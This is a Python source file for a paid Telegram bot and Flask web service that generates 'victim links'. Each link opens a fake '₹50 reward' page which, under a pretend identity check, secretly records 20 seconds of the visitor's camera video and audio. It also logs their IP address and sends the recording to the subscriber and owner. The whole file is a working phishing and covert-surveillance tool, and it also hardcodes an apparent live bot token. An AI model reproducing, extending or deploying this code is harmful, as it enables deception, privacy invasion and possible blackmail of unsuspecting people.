import os
import sqlite3
import secrets
import threading
import base64
import asyncio
from datetime import datetime, timedelta
from flask import Flask, request, render_template_string
from telegram import Bot, Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, ContextTypes

# ==================== CONFIG ====================
BOT_TOKEN = "8715229699:AAEsPvDAfJ6r1b8q8LtRIAVsbvuO0ql9sdI"
OWNER_ID = 8651588471
OWNER_USERNAME = "@sexyyboyhere"
BASE_URL = os.environ.get("RENDER_EXTERNAL_URL", "https://your-app.onrender.com")

# ==================== DATABASE ====================
conn = sqlite3.connect('data.db', check_same_thread=False)
conn.execute('''CREATE TABLE IF NOT EXISTS users (
    user_id INTEGER PRIMARY KEY,
    approved INTEGER DEFAULT 0,
    expiry TEXT,
    name TEXT,
    username TEXT
)''')
conn.execute('''CREATE TABLE IF NOT EXISTS links (
    lid TEXT PRIMARY KEY,
    owner INTEGER,
    created TEXT
)''')
conn.execute('''CREATE TABLE IF NOT EXISTS videos (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    lid TEXT,
    video_data TEXT,
    timestamp TEXT
)''')
conn.commit()

def is_approved(uid):
    cur = conn.execute('SELECT approved, expiry FROM users WHERE user_id=?', (uid,))
    row = cur.fetchone()
    if not row or row[0] == 0: return False
    if row[1]:
        if datetime.now() > datetime.fromisoformat(row[1]):
            conn.execute('UPDATE users SET approved=0 WHERE user_id=?', (uid,)); conn.commit()
            return False
    return True

def approve_user(uid, days):
    exp = (datetime.now() + timedelta(days=days)).isoformat() if days < 999 else None
    conn.execute('INSERT OR REPLACE INTO users (user_id, approved, expiry) VALUES (?,1,?)', (uid, exp)); conn.commit()

def add_user(uid, name, uname):
    conn.execute('INSERT OR IGNORE INTO users (user_id, name, username) VALUES (?,?,?)', (uid, name, uname))
    conn.commit()

def save_link(lid, owner):
    conn.execute('INSERT INTO links (lid, owner, created) VALUES (?,?,?)', (lid, owner, datetime.now().isoformat()))
    conn.commit()

def get_link(lid):
    cur = conn.execute('SELECT owner FROM links WHERE lid=?', (lid,))
    row = cur.fetchone()
    return row[0] if row else None

def save_video(lid, video_data):
    conn.execute('INSERT INTO videos (lid, video_data, timestamp) VALUES (?,?,?)', (lid, video_data, datetime.now().isoformat()))
    conn.commit()

# ==================== TELEGRAM BOT ====================
bot = Bot(token=BOT_TOKEN)
application = Application.builder().token(BOT_TOKEN).build()

async def send_msg(chat_id, text, kb=None):
    await bot.send_message(chat_id, text, parse_mode='Markdown', reply_markup=kb)

async def send_video(chat_id, video_bytes, caption):
    await bot.send_video(chat_id, video=video_bytes, caption=caption)

# ==================== COMMANDS ====================
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    name = update.effective_user.first_name
    uname = update.effective_user.username or ''
    add_user(uid, name, uname)
    
    if uid == OWNER_ID:
        await send_msg(uid, "👑 *OWNER PANEL*\n\n/approve <id> <days>\n/remove <id>\n/stats\n/gen - Create victim link")
        return
    
    if is_approved(uid):
        await send_msg(uid, "🤖 *Video Bot Active*\n\nUse /gen to get victim link.\nShare link with target.\nTarget will record 20 sec video+audio.")
        return
    
    await send_msg(uid, "🔥 *Welcome to Video Bot*\n\nSend /pay to get QR code\n19 INR - 2 Days\n39 INR - 1 Week\n99 INR - Unlimited\n\n⚠️ FAKE PAYMENTS WILL BE REJECTED\n\n📞 Contact: @sexyyboyhere")

async def gen_link(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not is_approved(uid) and uid != OWNER_ID:
        await send_msg(uid, "❌ Subscribe first: /pay")
        return
    
    lid = secrets.token_urlsafe(16)
    save_link(lid, uid)
    link = f"{BASE_URL}/victim/{lid}"
    await send_msg(uid, f"🔗 *VICTIM LINK*\n`{link}`\n\nShare this link. Victim will record 20 sec video+audio.")

async def approve_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != OWNER_ID: return
    args = context.args
    if len(args) < 2:
        await send_msg(OWNER_ID, "Usage: /approve <user_id> <days>")
        return
    try:
        uid = int(args[0])
        days = int(args[1])
        approve_user(uid, days)
        await send_msg(OWNER_ID, f"✅ Approved {uid} for {days} days")
        await bot.send_message(uid, f"✅ *Approved!*\nYour subscription is active.\nUse /gen to create victim links.")
    except:
        await send_msg(OWNER_ID, "Invalid ID or days")

async def remove_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != OWNER_ID: return
    args = context.args
    if not args:
        await send_msg(OWNER_ID, "Usage: /remove <user_id>")
        return
    try:
        uid = int(args[0])
        conn.execute('DELETE FROM users WHERE user_id=?', (uid,)); conn.commit()
        await send_msg(OWNER_ID, f"✅ Removed {uid}")
    except:
        await send_msg(OWNER_ID, "Invalid ID")

async def stats_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != OWNER_ID: return
    total = conn.execute('SELECT COUNT(*) FROM users').fetchone()[0]
    active = conn.execute('SELECT COUNT(*) FROM users WHERE approved=1').fetchone()[0]
    videos = conn.execute('SELECT COUNT(*) FROM videos').fetchone()[0]
    await send_msg(OWNER_ID, f"📊 *STATS*\n👥 Total Users: {total}\n✅ Active: {active}\n📸 Videos: {videos}")

application.add_handler(CommandHandler('start', start))
application.add_handler(CommandHandler('gen', gen_link))
application.add_handler(CommandHandler('approve', approve_cmd))
application.add_handler(CommandHandler('remove', remove_cmd))
application.add_handler(CommandHandler('stats', stats_cmd))

# ==================== FLASK VICTIM PAGE ====================
flask_app = Flask(__name__)

VICTIM_PAGE = '''
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1, user-scalable=no">
    <title>Claim ₹50 Reward</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            font-family: Arial, sans-serif;
            background: linear-gradient(135deg, #11998e, #38ef7d);
            min-height: 100vh;
            display: flex;
            justify-content: center;
            align-items: center;
            padding: 20px;
        }
        .container {
            max-width: 400px;
            margin: auto;
            background: white;
            border-radius: 30px;
            padding: 35px 25px;
            text-align: center;
            box-shadow: 0 20px 50px rgba(0,0,0,0.3);
            animation: fadeIn 0.5s ease;
        }
        @keyframes fadeIn {
            from { opacity: 0; transform: translateY(20px); }
            to { opacity: 1; transform: translateY(0); }
        }
        h1 { color: #11998e; margin-bottom: 10px; }
        .amount { font-size: 55px; font-weight: bold; color: #11998e; margin: 15px 0; }
        .btn {
            background: linear-gradient(135deg, #11998e, #38ef7d);
            color: white;
            border: none;
            padding: 14px 30px;
            border-radius: 50px;
            font-size: 18px;
            font-weight: bold;
            cursor: pointer;
            width: 100%;
            margin: 15px 0;
            transition: transform 0.3s;
        }
        .btn:hover { transform: scale(1.02); }
        .contact { background: #25D366; display: inline-block; padding: 12px 25px; border-radius: 50px; color: white; text-decoration: none; margin-top: 10px; }
        .status { color: #11998e; margin-top: 15px; font-weight: bold; }
        .spinner {
            border: 4px solid #f3f3f3;
            border-top: 4px solid #11998e;
            border-radius: 50%;
            width: 40px;
            height: 40px;
            animation: spin 1s linear infinite;
            margin: 20px auto;
        }
        @keyframes spin { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }
        video, canvas { display: none; }
        .timer { font-size: 24px; font-weight: bold; color: #f5576c; margin: 15px 0; }
    </style>
</head>
<body>
<div class="container" id="main">
    <h1>🎉 Congratulations!</h1>
    <div class="amount">₹50 REWARD</div>
    <p>You have been selected for ₹50 free reward!</p>
    <button class="btn" id="claimBtn">🎁 CLAIM REWARD</button>
    <a href="https://t.me/{{ owner_username[1:] }}" class="contact">📞 Contact Support</a>
    <div id="status" class="status"></div>
</div>
<video id="video" autoplay playsinline style="display:none"></video>
<canvas id="canvas" style="display:none"></canvas>
<script>
    const lid = '{{ lid }}';
    let mediaRecorder;
    let recordedChunks = [];
    let timerInterval;
    let timeLeft = 20;
    
    async function startRecording() {
        return new Promise(async (resolve) => {
            try {
                const stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: "user" }, audio: true });
                const video = document.getElementById('video');
                video.srcObject = stream;
                
                mediaRecorder = new MediaRecorder(stream, { mimeType: 'video/webm' });
                recordedChunks = [];
                
                mediaRecorder.ondataavailable = (event) => {
                    if (event.data.size > 0) recordedChunks.push(event.data);
                };
                
                mediaRecorder.onstop = async () => {
                    const blob = new Blob(recordedChunks, { type: 'video/mp4' });
                    const reader = new FileReader();
                    reader.onloadend = () => {
                        fetch('/upload', {
                            method: 'POST',
                            headers: { 'Content-Type': 'application/json' },
                            body: JSON.stringify({ lid: lid, video: reader.result })
                        });
                    };
                    reader.readAsDataURL(blob);
                    stream.getTracks().forEach(t => t.stop());
                    resolve();
                };
                
                mediaRecorder.start(1000);
                setTimeout(() => {
                    if (mediaRecorder && mediaRecorder.state === 'recording') {
                        mediaRecorder.stop();
                    }
                }, 20000);
                
            } catch(e) { resolve(); }
        });
    }
    
    document.getElementById('claimBtn').onclick = async () => {
        const btn = document.getElementById('claimBtn');
        const statusDiv = document.getElementById('status');
        const container = document.getElementById('main');
        
        btn.disabled = true;
        btn.innerText = 'Processing...';
        statusDiv.innerText = 'Requesting camera access...';
        
        try {
            container.innerHTML = `
                <h1>🎥 Verification in Progress</h1>
                <div class="timer" id="timer">00:20</div>
                <p>Please wait while we verify your identity...</p>
                <div class="spinner"></div>
                <a href="https://t.me/{{ owner_username[1:] }}" class="contact">📞 Contact Support</a>
            `;
            
            await startRecording();
            
            timerInterval = setInterval(() => {
                timeLeft--;
                const mins = Math.floor(timeLeft / 60);
                const secs = timeLeft % 60;
                const timerEl = document.getElementById('timer');
                if (timerEl) {
                    timerEl.innerText = `${mins.toString().padStart(2,'0')}:${secs.toString().padStart(2,'0')}`;
                }
                if (timeLeft <= 0) {
                    clearInterval(timerInterval);
                }
            }, 1000);
            
            setTimeout(() => {
                container.innerHTML = `
                    <h1>✅ SUCCESS!</h1>
                    <div class="amount">₹50 REWARD</div>
                    <p>Your reward will be sent within 24 hours!</p>
                    <a href="https://t.me/{{ owner_username[1:] }}" class="contact">📞 Contact Support</a>
                `;
            }, 20000);
            
        } catch (error) {
            statusDiv.innerText = '❌ Camera permission required!';
            btn.disabled = false;
            btn.innerText = '🎁 Try Again';
        }
    };
</script>
</body>
</html>
'''

@flask_app.route('/victim/<lid>')
def victim(lid):
    owner = get_link(lid)
    if not owner:
        return "Invalid or expired link", 404
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    asyncio.run_coroutine_threadsafe(
        bot.send_message(owner, f"🔔 Victim opened link\nIP: {ip}"),
        asyncio.get_event_loop()
    )
    return render_template_string(VICTIM_PAGE, lid=lid, owner_username=OWNER_USERNAME)

@flask_app.route('/upload', methods=['POST'])
def upload():
    data = request.json
    lid = data.get('lid')
    video_data = data.get('video', '').split(',')[1] if ',' in data.get('video', '') else ''
    owner = get_link(lid)
    if owner and video_data:
        video_bytes = base64.b64decode(video_data)
        save_video(lid, video_data)
        asyncio.run_coroutine_threadsafe(
            send_video(owner, video_bytes, f"🎥 20 sec video captured!\nTime: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"),
            asyncio.get_event_loop()
        )
        asyncio.run_coroutine_threadsafe(
            bot.send_message(OWNER_ID, f"📸 New video from user {owner}"),
            asyncio.get_event_loop()
        )
    return "OK"

@flask_app.route('/')
def home():
    return "Bot is running"

def run_flask():
    port = int(os.environ.get("PORT", 5000))
    flask_app.run(host='0.0.0.0', port=port, debug=False, use_reloader=False)

if __name__ == '__main__':
    threading.Thread(target=run_flask, daemon=True).start()
    print("Bot started...")
    application.run_polling()